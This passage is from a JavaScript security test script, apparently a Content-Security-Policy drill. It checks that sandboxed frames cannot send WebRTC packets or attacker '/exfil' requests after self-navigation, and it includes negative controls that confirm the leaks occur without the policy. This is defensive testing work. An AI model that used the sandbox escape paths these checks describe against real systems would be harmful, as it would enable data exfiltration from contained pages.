    'no WebRTC packet leaves a `blob:` page that the frame moved itself to',
    rtcBlob.probe?.results?.page === 'blob:' && rtcBlob.probe.results.gathering === true && rtcBlob.turnPackets === 0,
  ],
  [
    'no WebRTC packet leaves a `srcdoc` child frame',
    rtcSrcdoc.probe?.results?.page === 'about:' &&
      rtcSrcdoc.probe.results.gathering === true &&
      rtcSrcdoc.turnPackets === 0,
  ],
  ['NEGATIVE CONTROL: without the header, packets leave the `blob:` page', rtcBlobControl.turnPackets > 0],
  ['NEGATIVE CONTROL: without the header, packets leave the `srcdoc` frame', rtcSrcdocControl.turnPackets > 0],

  // ── R3-353: the containment survives a SAME-ORIGIN self-navigation ─────────
  // The finding: the M3 policy travelled with the birth URL, so re-birthing at
  // any other path on the same origin restored unrestricted `connect-src`. The
  // landing document deliberately carries NO policy of its own, so a refusal
  // here can only have come from the origin.
  [
    'after a same-origin self-navigation, egress is STILL contained (hardened origin)',
    selfNavHardened.probe?.results?.landingBlocked === true,
  ],
  [
    'the landing document carries NO policy of its own — the ORIGIN contained it',
    selfNavHardened.probe?.results?.landingHasOwnPolicy === false,
  ],
  [
    'NEGATIVE CONTROL: the same navigation on a policy-free origin is NOT contained',
    selfNavBaseline.probe?.results?.landingBlocked === false &&
      selfNavBaseline.probe?.results?.landingHasOwnPolicy === false,
  ],
  [
    'NEGATIVE CONTROL: and the attacker request DOES leave the frame there',
    selfNavBaseline.attackerRequests.some((u) => u.includes('/exfil')),
  ],
  [
    'no attacker request escaped the hardened origin after self-navigation',
    !selfNavHardened.attackerRequests.some((u) => u.includes('/exfil')),
  ],
  [
    'the hardened origin resolves an app route to a document that carries the policy',
    appRouteHardened.status === 200 && appRouteHardened.headerPolicy === HARDENED_CSP,
  ],
  [
    "the baseline DOCUMENT served from the hardened origin carries the policy too ('/index.html')",
    baselineDocOnHardened.status === 200 && baselineDocOnHardened.headerPolicy === HARDENED_CSP,
  ],
  [
    'NEGATIVE CONTROL: the same document on the baseline origin carries no policy',
    baselineDocOnBaseline.status === 200 && baselineDocOnBaseline.headerPolicy === null,
  ],
  // ── R3-354: a missing document 404s instead of being fabricated ────────────
  ['an unknown *.html 404s on the hardened origin (no fabricated document)', missingHtmlHardened.status === 404],
  ['an unknown *.html 404s on the baseline origin too', missingHtmlBaseline.status === 404],
];

let failed = 0;
for (const [label, ok] of checks) {
  if (!ok) failed++;
  console.log(`${ok ? '✅' : '❌'} ${label}`);
}
if (failed) {
  console.error(
    `\n${failed} check(s) failed. Raw:\n${JSON.stringify(
      {
        main,
        form,
        nav,
        navNoAllowlist,
        rtcDirect,
        rtcBlob,
        rtcSrcdoc,
        rtcBlobControl,
        rtcSrcdocControl,
        selfNavHardened,
        selfNavBaseline,
        missingHtmlHardened,
        missingHtmlBaseline,
        appRouteHardened,
        baselineDocOnHardened,
        baselineDocOnBaseline,
      },
      null,
      2,
    )}`,
  );
  process.exit(1);
}
console.log(`\n✅ M3 CSP drill passed — ${checks.length} checks.`);
